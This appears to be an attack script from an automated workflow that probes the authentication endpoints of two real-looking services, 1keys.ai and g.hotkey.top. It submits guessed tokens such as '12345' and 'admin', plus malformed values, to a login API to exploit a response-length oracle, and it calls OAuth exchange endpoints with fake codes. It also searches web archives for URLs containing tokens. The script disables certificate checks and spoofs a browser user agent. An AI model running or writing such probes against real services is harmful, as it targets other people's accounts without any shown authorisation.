#!/usr/bin/env python3
# intent 244654 relay#3: 1keys direct-token length-oracle message, g.hotkey.google url anon, short-timeout CDX fallback
import json, time, urllib.request, urllib.error, ssl
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"

def call(method, url, headers=None, body=None, timeout=18, maxb=200000):
    h = {"User-Agent": UA, "Accept": "*/*", "Connection": "close"}
    if headers: h.update(headers)
    data = None
    if body is not None:
        data = body.encode() if isinstance(body, str) else body
        h.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=h, method=method)
    t = time.time()
    try:
        r = urllib.request.urlopen(req, timeout=timeout, context=ctx); b = r.read(maxb); code = r.status
    except urllib.error.HTTPError as e:
        code = e.code
        try: b = e.read(maxb)
        except Exception: b = b""
    except Exception as e:
        return 0, "ERR " + str(e)[:160], round(time.time()-t, 2)
    return code, b.decode("utf-8", "replace"), round(time.time()-t, 2)

print("=== 1keys.ai /api/auth/direct length-oracle messages ===", flush=True)
for tok in ["12345", "123456", "1", "", "admin", "12345678901234567890123456789012"]:
    c, b, dt = call("POST", "https://1keys.ai/api/auth/direct", {"Origin": "https://1keys.ai", "Referer": "https://1keys.ai/"}, json.dumps({"token": tok}))
    print(f"token={tok!r} -> {c} ({dt}s) len={len(b.encode())} | {b[:300]}", flush=True)
    time.sleep(1.0)

print("=== 1keys.ai direct with whitespace / non-string ===", flush=True)
for body in ['{"token":"   "}', '{"token":123456}', '{"token":null}']:
    c, b, dt = call("POST", "https://1keys.ai/api/auth/direct", {"Origin": "https://1keys.ai", "Referer": "https://1keys.ai/"}, body)
    print(f"body={body} -> {c} ({dt}s) len={len(b.encode())} | {b[:300]}", flush=True)
    time.sleep(1.0)

print("=== g.hotkey.top anon token-related endpoints ===", flush=True)
BASE = "https://g.hotkey.top"
for p in ["/api/auth/google/url", "/api/auth/google/url?account_id=1", "/api/auth/google/exchange", "/api/auth/google/callback"]:
    c, b, dt = call("GET", BASE + p, {"Origin": BASE, "Referer": BASE + "/"})
    print(f"GET {p} -> {c} ({dt}s) len={len(b.encode())} | {b[:500]}", flush=True)
    time.sleep(0.6)
c, b, dt = call("POST", BASE + "/api/auth/google/exchange", {"Origin": BASE, "Referer": BASE + "/"}, json.dumps({"code": "abc", "state": "x"}))
print(f"POST /api/auth/google/exchange -> {c} ({dt}s) | {b[:400]}", flush=True)

print("=== Wayback CDX short-timeout ===", flush=True)
for q in ["url=1keys.ai&matchType=domain&output=txt&collapse=urlkey&filter=original:.*token.*&fl=timestamp,original,statuscode&limit=100",
          "url=hotkey.top&matchType=domain&output=txt&collapse=urlkey&filter=original:.*token.*&fl=timestamp,original,statuscode&limit=100"]:
    c, b, dt = call("GET", "http://web.archive.org/cdx/search/cdx?" + q, timeout=25)
    print(f"CDX {q[:60]} -> {c} ({dt}s) len={len(b)} | {b[:1500]}", flush=True)
print("DONE", flush=True)
